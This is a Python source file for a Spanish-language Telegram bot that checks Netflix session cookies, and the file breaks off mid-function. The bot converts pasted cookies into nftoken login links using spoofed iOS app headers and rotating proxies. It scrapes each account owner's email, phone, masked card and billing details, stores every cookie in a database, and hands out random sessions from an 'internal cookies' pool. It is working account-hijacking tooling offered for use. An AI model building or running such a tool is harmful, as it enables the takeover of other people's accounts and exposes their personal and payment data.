import os
import asyncio
import logging
import re
from typing import Dict, Optional, Tuple, List
import time
from threading import Thread
import sys
import json
import codecs
import requests
import html
import random
import sqlite3  # <--- NUEVO: Para base de datos local
from flask import Flask
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    filters,
    ContextTypes,
    CallbackQueryHandler,
)
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# --- CONFIGURACIÓN DE BASE DE DATOS ---
DB_FILE = "cookies_bot.db"

def init_db():
    """Inicializa la base de datos si no existe."""
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS accounts
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  netflix_id TEXT UNIQUE,
                  secure_netflix_id TEXT,
                  cookie_header TEXT,
                  status TEXT DEFAULT 'Pending',
                  last_checked TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')
    conn.commit()
    conn.close()

def save_cookie_to_db(netflix_id, secure_id, cookie_text):
    """Guarda o actualiza una cookie en la BD"""
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    try:
        c.execute("INSERT INTO accounts (netflix_id, secure_netflix_id, cookie_header, status) VALUES (?, ?, ?, 'Active')",
                  (netflix_id, secure_id, cookie_text))
    except sqlite3.IntegrityError:
        # Si ya existe, actualizamos el header y marcamos como activo
        c.execute("UPDATE accounts SET cookie_header=?, status='Active' WHERE netflix_id=?",
                  (cookie_text, netflix_id))
    conn.commit()
    conn.close()

def get_all_accounts_from_db():
    """Obtiene todas las cuentas guardadas para la web"""
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute("SELECT id, netflix_id, status FROM accounts")
    rows = c.fetchall()
    conn.close()
    return rows

BOT_TOKEN = os.environ.get("BOT_TOKEN")
PORT = int(os.environ.get("PORT", 10000))

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

app_flask = Flask(__name__)
application = None

# Inicializamos la DB al cargar
init_db()

# --- GESTOR DE PROXIES ROBUSTO ---
PROXIES_LIST = []
try:
    with open('proxies.txt', 'r') as f:
        for line in f:
            line = line.strip()
            if line:
                PROXIES_LIST.append(line)
except FileNotFoundError:
    logger.warning("No se encontró proxies.txt, se usará conexión directa.")

class ProxyRotator:
    def __init__(self, proxies_list):
        self.proxies = proxies_list
        self.index = 0
        if not self.proxies:
            self.proxies = [None] 

    def get_next_proxy(self):
        """Devuelve el siguiente proxy y rota el índice automáticamente."""
        proxy_str = self.proxies[self.index]
        self.index = (self.index + 1) % len(self.proxies)
        
        if proxy_str:
            return {'http': f'http://{proxy_str}', 'https': f'http://{proxy_str}'}
        return {}

    def create_session(self):
        """Crea una sesión con reintentos automáticos. Si un proxy falla, 
        la sesión intentará reintentar, pero como hemos rotado el índice globalmente,
        el próximo intento usará el siguiente proxy de la lista."""
        session = requests.Session()
        
        retry_strategy = Retry(
            total=3, 
            backoff_factor=1,
            status_forcelist=[429, 500, 502, 503, 504],
        )
        
        adapter = HTTPAdapter(max_retries=retry_strategy)
        session.mount("http://", adapter)
        session.mount("https://", adapter)
        
        return session

PROXY_MANAGER = ProxyRotator(PROXIES_LIST)

START_TEXT = (
    "╔══════════════════════════════╗\n"
    "║   🎬  C H E C K E R  B O T  🎬 ║\n"
    "╚══════════════════════════════╝\n\n"
    "Pega aquí tus cookies de Netflix.\n\n"
    "Bot by @AXELMOLINA123345"
)

HELP_TEXT = (
    "How it works:\n"
    "• Use /start then paste cookies.\n"
    "• Bot validates cookies using Netflix api.\n"
    "• If valid, bot converts it into a session login link (phone | pc | tv)\n"
    "• Cookies are automatically saved to your personal list."
)

# All recognized Netflix cookie names
NETFLIX_COOKIE_NAMES = {
    'netflixid', 'securenetflixid', 'netflixcookies', '__secure-netflixcookies',
    'nfvdid', 'flwssn', 'OptanonConsent', 'dsca', 'memclid', 'profilesNewSession',
    'cL', 'netflix-sans-normal-3-loaded', 'netflix-sans-bold-3-loaded',
    'pas', 'OptanonAlertBoxClosed', 'hasSeenCookieDisclosure'
}

COOKIE_NAME_RE = re.compile(
    r"(?i)\b(netflixid|securenetflixid|netflixcookies|__secure-netflixcookies|"
    r"nfvdid|flwssn|OptanonConsent|dsca|memclid|profilesNewSession|cL|"
    r"netflix-sans-normal-3-loaded|netflix-sans-bold-3-loaded|pas|"
    r"OptanonAlertBoxClosed|hasSeenCookieDisclosure)\b"
)
# More flexible regex for key=value parsing
COOKIE_KV_RE = re.compile(r"^([A-Za-z0-9_\-]+)\s*=\s*(.+?)$", re.DOTALL)


def _is_json_cookie(text: str) -> bool:
    """Check if text is JSON cookie array."""
    text = text.strip()
    if not (text.startswith('[') and text.endswith(']')):
        return False
    try:
        json.loads(text)
        return True
    except:
        return False


def _is_netscape_cookie(text: str) -> bool:
    """Check if text is Netscape format cookie (tab or space delimited)."""
    lines = text.strip().split('\n')
    if len(lines) < 1:
        return False

    for line in lines:
        line = line.strip()
        if not line or line.startswith('#'):
            continue

        # Try tab-delimited first
        if '\t' in line:
            parts = line.split('\t')
            if len(parts) >= 7:
                return True
        else:
            # Try space-delimited
            parts = line.split()
            if len(parts) >= 7:
                domain = parts[0]
                flag = parts[1]
                path = parts[2]
                secure = parts[3]
                try:
                    expiration = int(parts[4])
                    name = parts[5]
                    if domain.startswith('.') and flag in ['TRUE', 'FALSE'] and path == '/' and secure in ['TRUE', 'FALSE']:
                        return True
                except (ValueError, IndexError):
                    continue

    return False


def _looks_like_cookie_header(text: str) -> bool:
    t = text.strip().lower()
    return t.startswith("cookie:") or (";" in text and "=" in text)


def _extract_json_cookies(json_str: str) -> Dict[str, str]:
    """Extract cookies from JSON array format."""
    try:
        cookies_array = json.loads(json_str)
        kv: Dict[str, str] = {}

        if isinstance(cookies_array, list):
            for cookie_obj in cookies_array:
                if isinstance(cookie_obj, dict):
                    name = cookie_obj.get('name', '')
                    value = cookie_obj.get('value', '')
                    if name and value:
                        kv[name] = value
        return kv
    except Exception as e:
        logger.error(f"Error parsing JSON cookies: {e}")
        return {}


def _extract_netscape_cookies(netscape_str: str) -> Dict[str, str]:
    """Extract cookies from Netscape format (handles both tab and space delimited)."""
    kv: Dict[str, str] = {}
    lines = netscape_str.strip().split('\n')

    for line in lines:
        original_line = line
        line = line.strip()

        if not line or line.startswith('#'):
            continue

        # Determine delimiter (tab or space)
        if '\t' in line:
            parts = line.split('\t')
            delimiter = '\t'
        else:
            parts = line.split()
            delimiter = ' '

        if len(parts) >= 7:
            try:
                if delimiter == '\t':
                    domain = parts[0]
                    flag = parts[1]
                    path = parts[2]
                    secure = parts[3]
                    expiration = parts[4]
                    name = parts[5]
                    value = parts[6]
                else:
                    domain = parts[0]
                    flag = parts[1]
                    path = parts[2]
                    secure = parts[3]
                    try:
                        expiration = int(parts[4])
                    except ValueError:
                        continue
                    name = parts[5]

                    # Robust value extraction for space-delimited
                    match = re.match(r'^(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(.+)$', line)
                    if match:
                        value = match.group(7).strip()
                    else:
                        value = ' '.join(parts[6:])

                if name and value:
                    kv[name] = value
            except (ValueError, IndexError):
                continue

    return kv


def _extract_cookie_kv_pairs(text: str) -> Dict[str, str]:
    cleaned = re.sub(r"(?i)^\s*cookie\s*:\s*", "", text).strip()

    # Handle semicolon separated
    if ";" in cleaned:
        parts = [p.strip() for p in cleaned.split(";") if p.strip()]
    elif "\n" in cleaned:
        # Handle newline separated (Netscape-like without headers)
        parts = [p.strip() for p in cleaned.splitlines() if p.strip()]
    else:
        parts = [cleaned]

    kv: Dict[str, str] = {}
    for part in parts:
        m = COOKIE_KV_RE.match(part)
        if m:
            k = m.group(1).strip()
            v = m.group(2).strip()
            # Clean quotes if present
            if v.startswith('"') and v.endswith('"'):
                v = v[1:-1]
            kv[k] = v

    return kv


def _build_cookie_header(cookie_input: str) -> Optional[str]:
    """Parse any cookie format and build a cookie header string."""

    logger.info("Attempting to parse cookies...")

    # 1. Try JSON format
    if _is_json_cookie(cookie_input):
        logger.info("Detected JSON cookie format")
        kv = _extract_json_cookies(cookie_input)
        if kv:
            return "; ".join([f"{k}={v}" for k, v in kv.items()])

    # 2. Try Netscape format
    if _is_netscape_cookie(cookie_input):
        logger.info("Detected Netscape cookie format")
        kv = _extract_netscape_cookies(cookie_input)
        if kv:
            result = "; ".join([f"{k}={v}" for k, v in kv.items()])
            logger.info(f"Successfully parsed {len(kv)} cookies from Netscape format")
            return result

    # 3. Try Cookie Header format
    if _looks_like_cookie_header(cookie_input):
        logger.info("Detected Cookie header or key=value format")
        cleaned = re.sub(r"(?i)^\s*cookie\s*:\s*", "", cookie_input).strip()

        # If it's just key=value pairs without semicolons but with newlines
        if "=" in cleaned and ";" not in cleaned:
             kv = _extract_cookie_kv_pairs(cleaned)
             if kv:
                 return "; ".join([f"{k}={v}" for k, v in kv.items()])

        # Fallback: return as is if it looks like a raw header
        return cleaned

    # 4. Last resort: Raw key=value pairs
    logger.info("Attempting to parse as raw key=value pairs")
    kv = _extract_cookie_kv_pairs(cookie_input)
    if kv:
        return "; ".join([f"{k}={v}" for k, v in kv.items()])

    logger.warning("Could not parse cookies in any format")
    return None


def _safe_preview_cookie_keys(cookie_header: str) -> str:
    names = []
    for token in cookie_header.split(";"):
        token = token.strip()
        if "=" in token:
            k = token.split("=", 1)[0].strip()
            names.append(k)
    names = [n for n in names if n]
    return ", ".join(names[:8]) + ("…" if len(names) > 8 else "")


NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}


def _extract_netflix_id_from_cookie_header(cookie_header: str) -> Optional[str]:
    for token in cookie_header.split(";"):
        token = token.strip()
        if not token or "=" not in token:
            continue
        k, v = token.split("=", 1)
        if k.strip().lower() == "netflixid":
            return v.strip()
    return None


def _generate_nftoken(cookie_header: str, timeout_s: int = 30) -> Tuple[bool, str, Optional[str]]:
    netflix_id = _extract_netflix_id_from_cookie_header(cookie_header)
    if not netflix_id:
        return False, "Invalid or expired cookie. NetflixId not found.", None

    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"

    # Usamos la sesión con rotación automática
    session = PROXY_MANAGER.create_session()
    
    try:
        current_proxy = PROXY_MANAGER.get_next_proxy()
        
        r = session.get(
            NFTOKEN_API_URL,
            params=NFTOKEN_QUERY_PARAMS,
            headers=headers,
            timeout=timeout_s,
            proxies=current_proxy,
            verify=False
        )
        
        r.raise_for_status()
        data = r.json()

        td = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
        nftoken = td.get("token")

        if not nftoken:
            return False, "Invalid or expired cookie. Token generation failed.", None

        return True, "Token API returned a valid nftoken.", nftoken
        
    except Exception as e:
        logger.error(f"Error generating nftoken: {e}")
        return False, "Connection failed or invalid cookie.", None
    finally:
        session.close()


def _scrub_text(text: str) -> str:
    if not text:
        return "Unknown"
    return str(text)

def decode_text(value):
    if value is None:
        return "Unknown"

    value = str(value)

    try:
        value = codecs.decode(value, "unicode_escape")
    except Exception:
        pass

    value = html.unescape(value)
    value = re.sub(r'\\x([0-9A-Fa-f]{2})',
                   lambda m: bytes.fromhex(m.group(1)).decode('latin1'),
                   value)

    return value.strip()

def _check_netflix_cookie(cookie_header: str, timeout_s: int = 25) -> Dict[str, str]:
    cookie_dict: Dict[str, str] = {}
    for token in cookie_header.split(";"):
        token = token.strip()
        if not token or "=" not in token:
            continue
        k, v = token.split("=", 1)
        cookie_dict[k.strip()] = v.strip()

    if not cookie_dict.get("NetflixId"):
        return {"ok": False, "reason": "No NetflixId found in cookies"}

    session = requests.Session()
    session.cookies.update(cookie_dict)

    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/124.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
    }

    urls = [
        "https://www.netflix.com/YourAccount",
        "https://www.netflix.com/account",
        "https://www.netflix.com/account/membership",
    ]

    txt = ""
    resp = None

    # Try multiple URLs to find the one that loads account data
    for url in urls:
        try:
            # Usamos el gestor de proxies para obtener un proxy fresco
            current_proxy = PROXY_MANAGER.get_next_proxy()
            
            r = session.get(
                url, 
                headers=headers, 
                timeout=timeout_s, 
                allow_redirects=True, 
                verify=False,
                proxies=current_proxy
            )
            
            if r.status_code == 200 and r.text:
                # Check if we actually got account data, not just a generic page
                if "accountOwnerName" in r.text or "firstName" in r.text or "membershipStatus" in r.text:
                    resp = r
                    txt = r.text
                    break
        except Exception:
            continue

    if not resp or resp.status_code != 200:
        # Fallback: maybe the redirect happened immediately
        return {"ok": False, "reason": f"HTTP {resp.status_code if resp else 'error'} - No account data found"}

    if ("login" in (resp.url or "").lower()) or ("signin" in (resp.url or "").lower()):
        return {"ok": False, "reason": "Redirected to login"}

    def find(pattern: str) -> Optional[str]:
        m = re.search(pattern, txt)
        return decode_text(m.group(1)) if m else None

    # Improved extraction logic focusing on common patterns
    name = find(r'"accountOwnerName"\s*:\s*"([^"]+)"') or find(r'"firstName"\s*:\s*"([^"]+)"')
    plan_raw = find(r'localizedPlanName.{1,50}?value":"([^"]+)"') or find(r'"planName"\s*:\s*"([^"]+)"')
    plan = plan_raw or None
    country = (
        find(r'"countryOfSignup"\s*:\s*"([^"]+)"')
        or find(r'"countryCode"\s*:\s*"([^"]+)"')
        or find(r'"currentCountry"\s*:\s*"([^"]+)"')
    )
    email = (
        find(r'"emailAddress"\s*:\s*"([^"]+)"')
        or find(r'"email"\s*:\s*"([^"]+)"')
        or find(r'"loginId"\s*:\s*"([^"]+)"')
    )
    member_since = find(r'"memberSince":"([^"]+)"')
    next_billing = (
        find(r'"nextBillingDate":\{[^}]*"date":"([^T"]+)"')
        or find(r'"nextBilling"[^}]*"value":"([^"]+)"')
    )
    plan_price = (
        find(r'"planPrice":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"formattedPlanPrice"\s*:\s*"([^"]+)"')
    )
    payment = (
        find(r'"paymentMethod":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"paymentMethodType"\s*:\s*"([^"]+)"')
    )
    card = (
        find(r'"paymentCardDisplayString"\s*:\s*"([^"]+)"')
        or find(r'"displayText"\s*:\s*"([^"]+)"')
    )
    phone = (
        find(r'"phoneNumberDigits":\{[^}]*"value":"([^"]+)"')
        or find(r'"phoneNumber"\s*:\s*"([^"]+)"')
    )
    phone_ver = "Yes" if re.search(r'"isVerified":true', txt) else "No" if re.search(r'"isVerified":false', txt) else None
    quality = (
        find(r'"videoQuality":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"maxVideoQuality"\s*:\s*"([^"]+)"')
    )
    streams = (
        find(r'"maxStreams":\{"fieldType":"Numeric","value":([0-9]+)')
        or find(r'"maxStreams"\s*:\s*"?([0-9]+)"?')
    )
    hold = "Yes" if re.search(r'"isUserOnHold":true', txt) else "No" if re.search(r'"isUserOnHold":false', txt) else None
    extra = "Yes" if re.search(r'"showExtraMemberSection":\{"fieldType":"Boolean","value":true', txt) else "No" if re.search(r'"showExtraMemberSection"', txt) else None
    email_ver = "Yes" if re.search(r'"emailVerified"\s*:\s*true', txt) else "No" if re.search(r'"emailVerified"\s*:\s*false', txt) else None
    guid = find(r'"userGuid":\s*"([^"]+)"') or find(r'"ownerGuid":\s*"([^"]+)"')

    status_match = re.search(r'"membershipStatus":\s*"([^"]+)"', txt)
    ms = status_match.group(1) if status_match else None

    is_prem = ms == "CURRENT_MEMBER" if ms else bool(plan and "free" not in str(plan).lower())

    profiles: list = []
    try:
        # También rotamos proxy para esta petición
        profile_proxy = PROXY_MANAGER.get_next_proxy()
        rp = session.get("https://www.netflix.com/ManageProfiles", timeout=15, verify=False, proxies=profile_proxy)
        
        if rp.status_code == 200:
            # Try to find profiles in the initial script data too
            profiles += re.findall(r'"profileName"\s*:\s*"([^"]+)"', rp.text or "")
            if not profiles:
                profiles += re.findall(r'"displayName"\s*:\s*"([^"]+)"', rp.text or "")
            if not profiles:
                profiles += re.findall(r'"name"\s*:\s*"([^"]+)"', rp.text or "")
    except Exception:
        pass

    def decode_profile_name(name):
       try:
          name = codecs.decode(name, "unicode_escape")
       except Exception:
          pass
       return html.unescape(name)

    profiles_str = (
      ", ".join(decode_profile_name(_scrub_text(p)) for p in profiles)
      if profiles else None
   )

    return {
        "ok": True,
        "premium": str(is_prem),
        "name": name or "Unknown",
        "country": country or "Unknown",
        "plan": plan or "Unknown",
        "plan_price": plan_price or "Unknown",
        "member_since": member_since or "Unknown",
        "next_billing": next_billing or "Unknown",
        "payment_method": payment or "Unknown",
        "masked_card": card or "Unknown",
        "phone": phone or "Unknown",
        "phone_verified": phone_ver or "Unknown",
        "video_quality": quality or "Unknown",
        "max_streams": streams or "Unknown",
        "on_payment_hold": hold or "Unknown",
        "extra_member": extra or "Unknown",
        "email_verified": email_ver or "Unknown",
        "email": email or "Unknown",
        "profiles": profiles_str or "Unknown",
        "user_guid": guid or "Unknown",
        "membership_status": ms or "Unknown",
    }


# --- NUEVA FUNCIÓN PARA COOKIES INTERNAS (Más robusta) ---
def _load_internal_cookies():
    """Carga las cookies internas y devuelve una aleatoria con NetflixId y SecureNetflixId"""
    try:
        with open('internal_cookies.txt', 'r') as f:
            content = f.read()

        # Dividir por bloques [ ... ]
        blocks = re.split(r'\[|\]', content)[1:]  # Ignorar el primer elemento vacío

        valid_blocks = []
        for block in blocks:
            if not block.strip():
                continue

            lines = block.strip().split('\n')

            # Buscar NetflixId y SecureNetflixId en este bloque
            netflix_id = None
            secure_netflix_id = None

            for line in lines:
                parts = line.split()
                if len(parts) >= 7:
                    cookie_name = parts[5]
                    cookie_value = parts[6]

                    if cookie_name == 'NetflixId':
                        netflix_id = cookie_value
                    elif cookie_name == 'SecureNetflixId':
                        secure_netflix_id = cookie_value

            # Si tiene ambas cookies, es un bloque válido
            if netflix_id and secure_netflix_id:
                valid_blocks.append(f"NetflixId={netflix_id}; SecureNetflixId={secure_netflix_id}")

        if valid_blocks:
            return random.choice(valid_blocks)

    except FileNotFoundError:
        pass

    return None

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("Ver Información", callback_data='info')],
        [InlineKeyboardButton("Soporte", url='t.me/AXELMOLINA123345')]
    ]

    # Verificar si existen cookies internas para mostrar el botón
    internal_cookies_content = _load_internal_cookies()
    if internal_cookies_content:
        keyboard.append([InlineKeyboardButton("🍿 Cookies Internas", callback_data='internal_check')])

    reply_markup = InlineKeyboardMarkup(keyboard)

    try:
        logger.info(f"📱 /start from {update.effective_user.id}")
        await update.message.reply_text(START_TEXT, parse_mode="Markdown", reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"Error in start: {e}")

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if query.data == 'info':
        await query.edit_message_text("ℹ️ Este bot verifica cookies de Netflix y te da acceso directo.")
    elif query.data == 'support':
        await query.edit_message_text("🤝 Soporte: @AXELMOLINA123345")
    elif query.data == 'internal_check':
        # 1. Leer las cookies internas
        raw_cookies = _load_internal_cookies()

        if not raw_cookies:
            await query.edit_message_text("❌ No se encontró el archivo de cookies internas.")
            return

        msg = await query.edit_message_text("🔎 Usando cookie interna de respaldo...")

        loop = asyncio.get_running_loop()

        # 2. Construir el header usando la lógica existente
        cookie_header = _build_cookie_header(raw_cookies)

        if not cookie_header:
            await msg.edit_text("❌ Error parseando las cookies internas.")
            return

        # 3. Generar token
        ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)

        if ok and nftoken:
            # 4. Obtener datos de la cuenta
            acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)

            phone_link = f"https://www.netflix.com/unsupported?nftoken={nftoken}"
            desktop_link = f"https://www.netflix.com/browse?nftoken={nftoken}"
            tv_link = f"https://www.netflix.com/tv8?nftoken={nftoken}"

            # --- AQUÍ ESTÁ EL CAMBIO QUE PEDISTE ---
            acct_html = (
                "<b>✅ Cookie Interna Válida (Respaldo)</b>\n\n"
                "<b>Detalles de la cuenta:</b>\n"
                f"• Nombre: {html.escape(str(acct.get('name','Desconocido')))}\n"
                f"• Plan: {html.escape(str(acct.get('plan','Desconocido')))}\n"
                f"• Perfiles: {html.escape(str(acct.get('profiles','Desconocido')))}\n"
                f"• País: {html.escape(str(acct.get('country','Desconocido')))}\n"
                f"• Correo: {html.escape(str(acct.get('email','Desconocido')))}\n\n"
                "<b>Enlaces de acceso:</b>\n"
                f"📱 Phone: <a href=\"{phone_link}\">Abrir enlace</a>\n"
                f"🖥️ PC: <a href=\"{desktop_link}\">Abrir enlace</a>\n"
                f"📺 TV: <a href=\"{tv_link}\">Abrir enlace</a>\n\n"
                "🍿<b>QUÉ LO DISFRUTES MUCHO! 😎</b>"
            )
            # --------------------------------------

            caption_text = acct_html

            try:
                await msg.reply_photo(
                    photo="https://imgur.com/a/y86wTwb",
                    caption=caption_text,
                    parse_mode="HTML"
                )
                await msg.delete()
            except Exception as e:
                logger.error(f"Error enviando foto internal: {e}")
                await msg.edit_text(caption_text, parse_mode="HTML")
        else:
            await msg.edit_text(f"❌ La cookie interna expiró o es inválida: {detail}")

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("Cómo funciona", callback_data='help_info')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    try:
        logger.info(f"❓ /help from {update.effective_user.id}")
        await update.message.reply_text(HELP_TEXT, reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"Error in help: {e}")

async def handle_cookie_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if not update.message:
            return

        user_id = update.effective_user.id
        cookie_input = (update.message.text or "").strip()
        logger.info(f"📨 Message from {user_id}: {len(cookie_input)} chars")

        if not cookie_input:
            await update.message.reply_text("Please paste your cookies.")
            return

        cookie_header = _build_cookie_header(cookie_input)
        if not cookie_header:
            await update.message.reply_text(
                "❌ Could not parse cookies.\n\n"
                "Paste in one of these formats:\n"
                "• Full `Cookie:` header line\n"
                "• Netscape format (.txt cookie file) - **both tab and space delimited**\n"
                "• JSON array format\n"
                "• Key=Value pairs (NetflixId=..., SecureNetflixId=..., ...)\n\n"
                "Then send again."
            )
            return

        preview = _safe_preview_cookie_keys(cookie_header)
        msg = await update.message.reply_text(
            f"🔎 Comprobando las cookies de Netflix...\n"
        )

        loop = asyncio.get_running_loop()
        ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)

        if ok and nftoken:
            acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)

            phone_link = f"https://www.netflix.com/unsupported?nftoken={nftoken}"
            desktop_link = f"https://www.netflix.com/browse?nftoken={nftoken}"
            tv_link = f"https://www.netflix.com/tv8?nftoken={nftoken}"

            # --- AQUÍ PONES LA URL DE TU IMAGEN ---
            IMAGE_URL = "https://imgur.com/a/y86wTwb"
            # ---------------------------------------

            status_line = "✅ Verificación exitosa: Token generado correctamente."

            acct_html = (
                "<b>Detalles de la cuenta:</b>\n"
                f"• Nombre: {html.escape(str(acct.get('name','Desconocido')))}\n"
                f"• Plan: {html.escape(str(acct.get('plan','Desconocido')))}\n"
                f"• Perfiles: {html.escape(str(acct.get('profiles','Desconocido')))}\n"
                f"• País: {html.escape(str(acct.get('country','Desconocido')))}\n"
                f"• Correo: {html.escape(str(acct.get('email','Desconocido')))}"
            )

            caption_text = (
                "✅ Se ha detectado una cookie válida.\n\n"
                "Enlaces de inicio de sesión:\n"
                f"📱 Phone: <a href=\"{phone_link}\">Abrir enlace</a>\n"
                f"🖥️ PC: <a href=\"{desktop_link}\">Abrir enlace</a>\n"
                f"📺 TV: <a href=\"{tv_link}\">Abrir enlace</a>\n\n"
                f"{status_line}\n"
                f"{acct_html}"
            )

            try:
                # Intentamos enviar la imagen con el texto como descripción (caption)
                await msg.reply_photo(
                    photo=IMAGE_URL,
                    caption=caption_text,
                    parse_mode="HTML",
                    disable_notification=True
                )
                # Borramos el mensaje de "Verificando..." porque ya respondimos con la foto
                await msg.delete()

                # --- MEJORA CONCRETA: GUARDAR EN BD AUTOMÁTICAMENTE ---
                nfid = _extract_netflix_id_from_cookie_header(cookie_header)
                secnid = ""
                for token in cookie_header.split(";"):
                     token = token.strip()
                     if "=" in token and token.split("=")[0].strip().lower() == "securenetflixid":
                         secnid = token.split("=")[1].strip()

                if nfid:
                    save_cookie_to_db(nfid, secnid, cookie_header)
                    logger.info(f"✅ Cookie saved to DB for ID: {nfid}")

            except Exception as e:
                logger.error(f"Error enviando foto: {e}")
                # Si falla por alguna razón, enviamos solo el texto
                await msg.edit_text(caption_text, parse_mode="HTML")

            logger.info(f"✅ Cookie validation successful for {user_id}")
        else:
            await msg.edit_text(f"❌ {detail}")
            logger.warning(f"❌ Cookie validation failed for {user_id}: {detail}")
    except Exception as e:
        logger.error(f"Error in handle_cookie_text: {e}", exc_info=True)
        try:
            await update.message.reply_text(f"❌ Error processing request")
        except:
            pass


def run_bot_in_thread():
    """Run bot in a separate thread with signal handling disabled"""
    global application

    logger.info("=" * 60)
    logger.info("🤖 NETFLIX COOKIE CHECKER BOT")
    logger.info("=" * 60)

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN not set!")
        return

    try:
        # Create a new event loop for this thread
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)

        logger.info("✅ Event loop created")
        logger.info("🏗️ Building application...")

        # Build application
        application = ApplicationBuilder().token(BOT_TOKEN).build()

        logger.info("✅ Application built successfully")
        logger.info("📌 Adding handlers...")

        application.add_handler(CommandHandler("start", start))
        application.add_handler(CommandHandler("help", help_command))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_cookie_text))
        application.add_handler(CallbackQueryHandler(button_handler))

        logger.info("✅ Handlers registered")
        logger.info("🚀 Starting polling...\n")

        # Run polling WITHOUT signal handlers (they don't work in threads)
        loop.run_until_complete(
            application.run_polling(
                allowed_updates=Update.ALL_TYPES,
                stop_signals=()  # Disable signal handling in thread
            )
        )

    except Exception as e:
        logger.error(f"❌ Bot error: {e}", exc_info=True)
        application = None
    finally:
        # Cleanup loop properly
